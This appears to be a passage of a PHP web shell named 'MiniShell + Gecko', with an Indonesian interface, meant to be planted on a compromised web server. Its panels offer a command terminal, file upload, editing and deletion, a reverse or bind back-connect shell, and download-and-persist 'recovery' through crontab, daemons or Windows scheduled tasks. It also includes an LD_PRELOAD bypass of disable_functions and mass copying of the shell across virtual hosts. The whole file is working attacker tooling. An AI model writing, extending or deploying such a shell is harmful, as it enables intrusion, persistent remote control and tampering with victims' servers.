if ($tab === 'bc' && isset($_POST['bc_go'])) {
    $bc_html = mini_bc_run(
        isset($_POST['bc_lang']) ? (string)$_POST['bc_lang'] : '',
        isset($_POST['bc_ip']) ? (string)$_POST['bc_ip'] : '',
        isset($_POST['bc_port']) ? (string)$_POST['bc_port'] : '',
        isset($_POST['bc_method']) ? (string)$_POST['bc_method'] : 'back',
        isset($_POST['bc_ncpath']) ? (string)$_POST['bc_ncpath'] : ''
    );
}




if (isset($_POST['zip_del']) && isset($_POST['files'])) {
    $zip = new ZipArchive();
    $zipName = "archive_" . time() . ".zip";
    if ($zip->open($zipName, ZipArchive::CREATE) === TRUE) {
        foreach ($_POST['files'] as $f) {
            $fPath = $dir . '/' . $f;
            if (is_dir($fPath)) {
                $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($fPath), RecursiveIteratorIterator::LEAVES_ONLY);
                foreach ($files as $file) {
                    if (!$file->isDir()) {
                        $filePath = $file->getRealPath();
                        $relativePath = substr($filePath, strlen($dir) + 1);
                        $zip->addFile($filePath, $relativePath);
                    }
                }
            } else {
                $zip->addFile($fPath, $f);
            }
        }
        $zip->close();
        $msg = "File berhasil di-zip menjadi $zipName";
    }
}

if (isset($_GET['unzip'])) {
    $zipFile = $dir . '/' . $_GET['unzip'];
    $zip = new ZipArchive;
    if ($zip->open($zipFile) === TRUE) {
        $zip->extractTo($dir);
        $zip->close();
        $msg = "Unzip berhasil!";
    } else {
        $msg = "Gagal unzip!";
    }
}

if (isset($_FILES['u_file'])) {
    if ($u_f($_FILES['u_file']['tmp_name'], $dir . '/' . $_FILES['u_file']['name'])) {
        $msg = "Upload Berhasil!";
    }
}

if (isset($_GET['del'])) {
    $target = $dir . '/' . $_GET['del'];
    if (is_dir($target)) { $s_e("rm -rf " . escapeshellarg($target)); } 
    else { unlink($target); }
    header("Location: ?d=" . ep($dir));
}

if (isset($_POST['bulk_del']) && isset($_POST['files'])) {
    foreach ($_POST['files'] as $f) {
        $target = $dir . '/' . $f;
        if (is_dir($target)) { $s_e("rm -rf " . escapeshellarg($target)); } 
        else { unlink($target); }
    }
    $msg = "File terpilih berhasil dihapus!";
}

if (isset($_POST['rename_submit'])) {
    if (rename($dir . '/' . $_POST['old'], $dir . '/' . $_POST['new'])) {
        $msg = "Rename berhasil!";
    }
}

if (isset($_POST['chmod_submit'])) {
    if (chmod($dir . '/' . $_POST['target'], octdec($_POST['chmod_val']))) {
        $msg = "Chmod berhasil!";
    }
}

if (isset($_POST['save'])) {
    $f_p_c($_POST['path'], $_POST['content']);
    $msg = "File berhasil disimpan!";
}

if (isset($_POST['create_file']) && !empty($_POST['new_filename'])) {
    $new_file = $dir . '/' . basename($_POST['new_filename']);
    if (!file_exists($new_file)) {
        $f_p_c($new_file, '');
        $msg = "File '{$_POST['new_filename']}' berhasil dibuat!";
    } else {
        $msg = "File sudah ada!";
    }
}

if (isset($_POST['create_dir']) && !empty($_POST['new_dirname'])) {
    $new_dir = $dir . '/' . basename($_POST['new_dirname']);
    if (!is_dir($new_dir)) {
        mkdir($new_dir, 0755);
        $msg = "Folder '{$_POST['new_dirname']}' berhasil dibuat!";
    } else {
        $msg = "Folder sudah ada!";
    }
}

$writable_dirs = [];
if (isset($_POST['find_writable'])) {
    try {
        $iterator = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($dir, RecursiveDirectoryIterator::SKIP_DOTS | FilesystemIterator::FOLLOW_SYMLINKS),
            RecursiveIteratorIterator::SELF_FIRST
        );
        $iterator->setMaxDepth(6);
        foreach ($iterator as $item) {
            if ($item->isDir() && is_writable($item->getPathname())) {
                $writable_dirs[] = $item->getPathname();
            }
        }
    } catch (Exception $e) {}
}

$out = "";
if (isset($_POST['cmd'])) { $out = "";
$termPath = "";
if (isset($_POST['cmd']) && trim((string)$_POST['cmd']) !== '') {
    $termRes = mini_terminal_run((string)$_POST['cmd'], $dir);
    $out = $termRes['html'];
    $termPath = $termRes['path'];
} }

function ep($p) { return str_replace(array('%2F', '%3A'), array('/', ':'), rawurlencode($p)); }

function get_perms($f) { return substr(sprintf('%o', fileperms($f)), -4); }

function get_owner($f) {
    if (function_exists('posix_getpwuid')) {
        $info = posix_getpwuid(fileowner($f));
        return $info['name'];
    }
    return fileowner($f);
}

function formatSize($bytes) {
    if ($bytes >= 1073741824) { $bytes = number_format($bytes / 1073741824, 2) . ' GB'; }
    elseif ($bytes >= 1048576) { $bytes = number_format($bytes / 1048576, 2) . ' MB'; }
    elseif ($bytes >= 1024) { $bytes = number_format($bytes / 1024, 2) . ' KB'; }
    elseif ($bytes > 1) { $bytes = $bytes . ' bytes'; }
    else { $bytes = '0 bytes'; }
    return $bytes;
}

$parts = explode('/', $dir);
?>
<!DOCTYPE html>
<html style="background:#111;color:#ccc;font-family:monospace;">
<head>
    <title>MiniShell + Gecko</title>
    <style>
        a { color: cyan; text-decoration: none; }
        a:hover { text-decoration: underline; }
        input[type="text"] { background: #222; color: #fff; border: 1px solid #444; padding: 2px; }
        input[type="submit"], button { cursor: pointer; }
        table tr:hover { background: #222; }
        .nav-header { display: flex; justify-content: space-between; align-items: center; border: 1px solid #333; padding: 10px; margin-bottom: 10px; }
    </style>
    <script>
        function toggleSelect(source) {
            checkboxes = document.getElementsByName('files[]');
            for(var i in checkboxes) checkboxes[i].checked = source.checked;
        }
    </script>
</head>
<body style="padding:20px; background:#111; color:#ccc; display: block; height: auto;">

<div class="nav-header">
    <div>
        📍 <?php 
        $path_build = "";
        foreach($parts as $p) {
            if($p==="") { echo "<a href='?d=/'>/</a>"; $path_build="/"; continue; }
            /* segmen pertama path Windows ("C:") tanpa slash di depan, supaya link tidak pernah jadi "/C:/..." */
            if($path_build === "") { $path_build = $p; }
            else {             $path_build .= ($path_build=="/" ? "" : "/") . $p;}
            echo "<a href='?d=".ep($path_build)."'>$p</a>/";
        }
        ?>
    </div>
    <form method="post" style="margin:0;">
        <button type="submit" name="logout" value="1" style="padding:4px 10px;font-size:12px;">Logout</button>
    </form>
</div>

<div style="border:1px solid #333;padding:8px;margin-bottom:10px;display:flex;gap:12px;flex-wrap:wrap;align-items:center;">
    <a href="?d=<?= ep($dir) ?>&tab=files" style="color:<?= $tab==='files'?'#0f0':'cyan' ?>;">Files</a>
    <a href="?d=<?= ep($dir) ?>&tab=recover" style="color:<?= $tab==='recover'?'#0f0':'cyan' ?>;">Recover</a>
    <a href="?d=<?= ep($dir) ?>&tab=preload" style="color:<?= $tab==='preload'?'#0f0':'cyan' ?>;">Preload</a>
    <a href="?d=<?= ep($dir) ?>&tab=mass" style="color:<?= $tab==='mass'?'#0f0':'cyan' ?>;">Mass Copy</a>
    <a href="?d=<?= ep($dir) ?>&tab=bc" style="color:<?= $tab==='bc'?'#0f0':'cyan' ?>;">BC</a>
    <a href="?d=<?= ep($dir) ?>&tab=proc" style="color:<?= $tab==='proc'?'#0f0':'cyan' ?>;">Proc</a>
    <a href="?d=<?= ep($dir) ?>&tab=search" style="color:<?= $tab==='search'?'#0f0':'cyan' ?>;">Search</a>
</div>


<?php if ($tab === 'recover'): ?>
<div style="border:1px solid #333;padding:12px;margin-bottom:10px;">
    <h3 style="margin:0 0 10px 0;color:#0f0;">| Auto Recover + Persistence |</h3>
    <form method="post" id="rec_form">
        <input type="hidden" name="gecko_recover" value="1">
        <div style="margin:6px 0;">OS:
            <select name="os" id="rec_os" onchange="recOs(this)" style="background:#222;color:#fff;border:1px solid #444;">
                <option value="linux"<?= $selOs==='linux'?' selected':'' ?>>Linux</option>
                <option value="windows"<?= $selOs==='windows'?' selected':'' ?>>Windows</option>
                <option value="windowsbc"<?= $selOs==='windowsbc'?' selected':'' ?>>Windows BC Recover</option>
            </select>
        </div>
        <div id="rec_dl" style="display:<?= $selOs==='windowsbc'?'none':'block' ?>;">
            <div style="margin:6px 0;">DIR_PATH: <input type="text" name="dir" value="<?= mini_h($dir) ?>" style="width:70%;"></div>
            <div style="margin:6px 0;">FILE_NAME: <input type="text" name="file" value="index.php" style="width:30%;"></div>
            <div style="margin:6px 0;">DOWNLOAD_URL: <input type="text" name="url" value="" style="width:70%;"></div>
        </div>
        <div id="rec_lin" style="display:<?= $selOs==='linux'?'block':'none' ?>;margin:6px 0;">Persist:
            <select name="persist" style="background:#222;color:#fff;border:1px solid #444;">
                <option value="1">ON (daemon+crontab)</option>
                <option value="0">OFF (one-shot)</option>
            </select>
        </div>
        <div id="rec_win" style="display:<?= ($selOs==='windows'||$selOs==='windowsbc')?'block':'none' ?>;">
            <div style="margin:6px 0;">PS1_DIRPATH: <input type="text" name="ps1path" value="C:/Windows/Temp/file.ps1" style="width:70%;"></div>
            <div style="margin:6px 0;">Taskname: <input type="text" name="taskname" value="RevSecure" style="width:30%;"></div>
        </div>
        <div id="rec_bc" style="display:<?= $selOs==='windowsbc'?'block':'none' ?>;">
            <div style="margin:6px 0;">IP: <input type="text" name="bcip" value="" style="width:25%;">&nbsp; PORT: <input type="text" name="bcport" value="443" style="width:80px;"></div>
        </div>
        <div style="margin:6px 0;"><button type="submit" style="padding:6px 14px;">Recover</button></div>
    </form>
    <script>
    function recOs(s){
        var v=s.value;
        document.getElementById('rec_dl').style.display = (v==='windowsbc')?'none':'block';
        document.getElementById('rec_lin').style.display = (v==='linux')?'block':'none';
        document.getElementById('rec_win').style.display = (v==='linux')?'none':'block';
        document.getElementById('rec_bc').style.display = (v==='windowsbc')?'block':'none';
    }
    </script>
    <?php
    if (is_array($gecko_out)) {
        mini_print_gecko($gecko_out['r'], $gecko_out['title']);
        if (!empty($gecko_out['persist'])) {
            mini_print_gecko($gecko_out['persist'], '=== persistence ===');
        }
    }
    ?>
</div>
<?php elseif ($tab === 'bc'): ?>
<div style="border:1px solid #333;padding:12px;margin-bottom:10px;">
    <h3 style="margin:0 0 10px 0;color:#0f0;">| Back Connect |</h3>
    <?= mini_bc_form(
        isset($_POST['bc_lang']) && (string)$_POST['bc_lang'] !== '' ? (string)$_POST['bc_lang'] : (mini_sys_win() ? 'bcwin' : 'php'),
        isset($_POST['bc_ip']) && trim((string)$_POST['bc_ip']) !== '' ? (string)$_POST['bc_ip'] : (isset($_SERVER['REMOTE_ADDR']) ? (string)$_SERVER['REMOTE_ADDR'] : ''),
        isset($_POST['bc_port']) && trim((string)$_POST['bc_port']) !== '' ? (string)$_POST['bc_port'] : '2012',
        isset($_POST['bc_method']) && (string)$_POST['bc_method'] === 'bind' ? 'bind' : 'back',
        isset($_POST['bc_ncpath']) ? (string)$_POST['bc_ncpath'] : ''
    ) ?>
    <?= $bc_html ?>
</div>
<?php elseif ($tab === 'proc'): ?>
<div style="border:1px solid #333;padding:12px;margin-bottom:10px;">
    <h3 style="margin:0 0 10px 0;color:#0f0;">| Proc |</h3>
    <?= $proc_html ?>
</div>
<?php elseif ($tab === 'search'): ?>
<div style="border:1px solid #333;padding:12px;margin-bottom:10px;">
    <h3 style="margin:0 0 10px 0;color:#0f0;">| Search |</h3>
    <form method="post" style="margin-bottom:8px;">
        <input type="hidden" name="wfile_go" value="1">
        Dir: <input type="text" name="sdir" value="<?= mini_h($dir) ?>" style="width:55%;">
        Ext: <input type="text" name="sext" value="php" size="6">
        Method:
        <select name="smethod" style="background:#222;color:#fff;border:1px solid #444;">
            <option value="files">Find All Writable Files</option>
            <option value="dirs">Find All Writable Dirs</option>
            <option value="all">Find All Readable And Writable Files</option>
        </select>
        <button type="submit" style="padding:4px 12px;">Search</button>
    </form>
    <form method="post">
        Dir: <input type="text" name="sdir" value="<?= mini_h($dir) ?>" style="width:55%;">
        String: <input type="text" name="sstring" value="" style="width:30%;">
        Ext: <input type="text" name="sext" value="*" size="6">
        Method:
        <select name="smethod" style="background:#222;color:#fff;border:1px solid #444;">
            <option value="str">Find String In Files</option>
            <option value="name">Find Files By Name</option>
        </select>
        <button type="submit" name="str_go" value="1" style="padding:4px 12px;">Search</button>
    </form>
    <?= $search_html ?>
</div>
<?php elseif ($tab === 'preload'): ?>
<div style="border:1px solid #333;padding:12px;margin-bottom:10px;">
    <h3 style="margin:0 0 10px 0;color:#0f0;">| Bypass disable_functions (LD_PRELOAD) |</h3>
    <form method="post">
        <input type="hidden" name="gecko_preload" value="1">
        <div style="margin:6px 0;">Mode:
            <select name="pmode" style="background:#222;color:#fff;border:1px solid #444;">
                <option value="cmd">Execute command</option>
                <option value="recover">Recovery (via preload)</option>
            </select>
        </div>
        <div style="margin:6px 0;">CMD: <input type="text" name="pcmd" value="id" style="width:70%;"></div>
        <hr style="border-color:#333;">
        <div style="margin:6px 0;">DIR_PATH: <input type="text" name="dir" value="<?= mini_h($dir) ?>" style="width:70%;"></div>
        <div style="margin:6px 0;">FILE_NAME: <input type="text" name="file" value="index.php" style="width:30%;"></div>
        <div style="margin:6px 0;">DOWNLOAD_URL: <input type="text" name="url" value="" style="width:70%;"></div>
        <div style="margin:6px 0;">Persist:
            <select name="persist" style="background:#222;color:#fff;border:1px solid #444;">
                <option value="1">ON (daemon+crontab)</option>
                <option value="0">OFF (one-shot)</option>
            </select>
            <button type="submit" style="padding:6px 14px;margin-left:8px;">Run</button>
        </div>
    </form>
    <?php if (is_array($gecko_out)) mini_print_gecko($gecko_out['r'], $gecko_out['title']); ?>
</div>
<?php elseif ($tab === 'mass'): ?>
<div style="border:1px solid #333;padding:12px;margin-bottom:10px;">
    <h3 style="margin:0 0 10px 0;color:#0f0;">| Mass Copy (v1 / v2 / v3) |</h3>
    <form method="post">
        <input type="hidden" name="gecko_mass" value="1">
        <div style="margin:6px 0;">Source file: <input type="text" name="src" value="<?= mini_h(rtrim($dir, '/').'/index.php') ?>" style="width:70%;"></div>
        <div style="margin:6px 0;">Mode:
            <select name="mode" onchange="document.getElementById('mc_base_wrap').style.display=(this.value==='v1'?'block':'none');" style="background:#222;color:#fff;border:1px solid #444;">
                <option value="v1">v1 folder</option>
                <option value="v2">v2 system</option>
                <option value="v3">v3 vhost</option>
            </select>
        </div>
        <div id="mc_base_wrap" style="margin:6px 0;">Base path: <input type="text" name="base" value="<?= mini_h($dir) ?>" style="width:70%;"></div>
        <button type="submit" style="padding:6px 14px;margin-top:8px;">Mass Copy</button>
    </form>
    <?php if (is_array($gecko_out)) mini_print_gecko($gecko_out['r'], $gecko_out['title']); ?>
</div>
<?php else: ?>
<div style="border:1px solid #333;padding:10px;margin-bottom:10px;">
    <form method="post" enctype="multipart/form-data" style="display:inline; flex-direction: row; align-items: center;">
        📤 Upload: <input type="file" name="u_file" style="width: auto; background: none; box-shadow: none; display: inline; font-size: 12px;">
        <input type="submit" value="Upload" style="width: auto; padding: 5px 10px;">
    </form>
    <?php if(isset($msg)) echo " | <b style='color:lime'>$msg</b>"; ?>
    <div style="margin-top:8px; display:flex; gap:10px; flex-wrap:wrap; align-items:center;">
        <form method="post" style="display:inline-flex; align-items:center; gap:5px;">
            📄 <input type="text" name="new_filename" placeholder="nama file baru" style="width:160px; padding:4px 8px; font-size:12px;">
            <input type="submit" name="create_file" value="Create File" style="width:auto; padding:4px 10px; font-size:12px;">
        </form>
        <span style="color:#555;">|</span>
        <form method="post" style="display:inline-flex; align-items:center; gap:5px;">
            📁 <input type="text" name="new_dirname" placeholder="nama folder baru" style="width:160px; padding:4px 8px; font-size:12px;">
            <input type="submit" name="create_dir" value="Create Dir" style="width:auto; padding:4px 10px; font-size:12px;">
        </form>
    </div>
    <div style="margin-top:8px;">
        <form method="post" style="display:inline;">
            <input type="submit" name="find_writable" value="🔍 Find Writable Dir" style="width:auto; padding:4px 12px; font-size:12px; background:#333; color:#ff0; border:1px solid #555; cursor:pointer;">
        </form>
        <?php if(isset($_POST['find_writable'])): ?>
        <div style="margin-top:8px; background:#111; border:1px solid #333; padding:8px; max-height:200px; overflow-y:auto; font-size:12px;">
            <?php if(empty($writable_dirs)): ?>
                <span style="color:#f55;">Tidak ada direktori writable ditemukan di bawah <?= htmlspecialchars($dir) ?></span>
            <?php else: ?>
                <span style="color:#aaa;">Ditemukan <?= count($writable_dirs) ?> writable dir dari <?= htmlspecialchars($dir) ?>:</span><br><br>
                <?php foreach($writable_dirs as $wd): ?>
                    <a href="?d=<?= ep($wd) ?>" style="color:#0f0; display:block; word-break:break-all;"><?= htmlspecialchars($wd) ?></a>
                <?php endforeach; ?>
            <?php endif; ?>
        </div>
        <?php endif; ?>
    </div>
</div>

<div style="border:1px solid #333;padding:10px;margin-bottom:10px;">
    <form method="post" style="flex-direction: row;">
        <input type="text" name="cmd" style="width:80%; text-align: left; padding-left: 10px;" placeholder="Terminal Command...">
        <button type="submit" style="padding: 10px;">Run</button>
    </form>
    <?php if($out): ?><pre style="background:#000;padding:10px;color:#0f0;border:1px solid #0f0; overflow:auto; text-align: left; width: 98%;"><?= $out ?></pre><?php endif; ?>
    <?php if(!empty($termPath)): ?><div style="margin-top:6px;font-size:12px;color:#aaa;">cwd: <a href="?d=<?= ep($termPath) ?>" style="color:#0f0;"><?= htmlspecialchars($termPath) ?></a> (hasil cd dari terminal)</div><?php endif; ?>
</div>

<?php if(isset($_GET['edit'])): ?>
<div style="border:1px solid #333;padding:10px;margin-bottom:10px;">
    <h3>Editing: <?= basename($_GET['edit']) ?></h3>
    <form method="post" style="align-items: flex-start;">
        <input type="hidden" name="path" value="<?= $_GET['edit'] ?>">
        <textarea name="content" style="width:100%;height:300px;background:#222;color:#fff; border: 1px solid #444;"><?= htmlspecialchars($f_g_c($_GET['edit'])) ?></textarea><br>
        <div>
            <button type="submit" name="save" style="background:green;color:white;padding:5px 15px; border: none; cursor: pointer;">Save Changes</button>
            <a href="?d=<?= ep($dir) ?>" style="color:red;margin-left:10px; font-size: 14px;">Cancel</a>
        </div>
    </form>
</div>
<?php endif; ?>

<form method="post">
<table width="100%" border="1" style="border-collapse:collapse;border-color:#333;">
    <tr style="background:#222;">
        <th width="20px"><input type="checkbox" onclick="toggleSelect(this)" style="width: auto; margin: 0;"></th>
        <th>Name</th>
        <th>Size</th>
        <th>Owner</th>
        <th>Perms</th>
        <th>Action</th>
    </tr>
    <?php
    $items = scandir($dir);
    $folders = []; $files = [];
    foreach($items as $i) {
        if($i == "." || $i == "..") continue;
        if(is_dir($dir."/".$i)) $folders[] = $i; else $files[] = $i;
    }
    $sorted_items = array_merge($folders, $files);

    foreach($sorted_items as $i) {
        $full = $dir."/".$i;
        $is_d = is_dir($full);
        $size = $is_d ? "—" : formatSize(filesize($full));
        $perm = get_perms($full);
        $owner = get_owner($full);
        $writable = is_writable($full);
        ?>
        <tr>
            <td align="center"><input type="checkbox" name="files[]" value="<?= $i ?>" style="width: auto; margin: 0;"></td>
            <td style="padding-left: 5px;">
                <?php if($is_d): ?>
                    📁 <a href="?d=<?= ep($full) ?>" style="color:yellow"><?= $i ?></a>
                <?php else: ?>
                    📄 <a href="?d=<?= ep($dir) ?>&edit=<?= ep($full) ?>" style="color:white"><?= $i ?></a>
                <?php endif; ?>
            </td>
            <td align="right" style="padding-right:10px;"><?= $size ?></td>
            <td align="center"><?= $owner ?></td>
            <td align="center">
                <span style="color: <?= $writable ? '#00ff00' : '#ff0000'; ?>;">
                    <?= $perm ?>
                </span>
            </td>
            <td align="center">
                <div style="display: flex; justify-content: center; align-items: center; gap: 5px;">
                    <form method="post" style="display:inline; flex-direction: row; width: auto;">
                        <input type="hidden" name="old" value="<?= $i ?>">
                        <input type="text" name="new" value="<?= $i ?>" size="10" style="font-size: 10px; padding: 2px; margin: 0; width: 60px;">
                        <input type="submit" name="rename_submit" value="Rename" style="font-size:10px; padding: 2px 5px; margin: 0; width: auto;">
                    </form>
                    |
                    <form method="post" style="display:inline; flex-direction: row; width: auto;">
                        <input type="hidden" name="target" value="<?= $i ?>">
                        <input type="text" name="chmod_val" value="<?= $perm ?>" size="4" style="font-size: 10px; padding: 2px; margin: 0; width: 40px;">
                        <input type="submit" name="chmod_submit" value="Chmod" style="font-size:10px; padding: 2px 5px; margin: 0; width: auto;">
                    </form>
                    |
                    <?php 
                    if(!$is_d) echo '<a href="?d='.ep($dir).'&edit='.ep($full).'" style="color:lime; font-size: 11px;">Edit</a> | ';
                    if(strtolower(pathinfo($i, PATHINFO_EXTENSION)) == 'zip') echo '<a href="?d='.ep($dir).'&unzip='.ep($i).'" style="color:orange; font-size: 11px;">Unzip</a> | ';
                    ?>
                    <a href="?d=<?= ep($dir) ?>&del=<?= ep($i) ?>" style="color:red; font-size: 11px;" onclick="return confirm('Hapus?')">Del</a>
                </div>
            </td>
        </tr>
        <?php
    }
    ?>
</table>
<div style="margin-top:10px;">
    <input type="submit" name="bulk_del" value="Delete Selected" style="background:#900;color:white;padding:5px 15px;cursor:pointer; width: auto; font-size: 12px;" onclick="return confirm('Hapus file yang dipilih?')">
    <input type="submit" name="zip_del" value="Zip Selected" style="background:#2980b9;color:white;padding:5px 15px;cursor:pointer; width: auto; font-size: 12px;">
</div>
</form>

<?php endif; ?>
</body>
</html>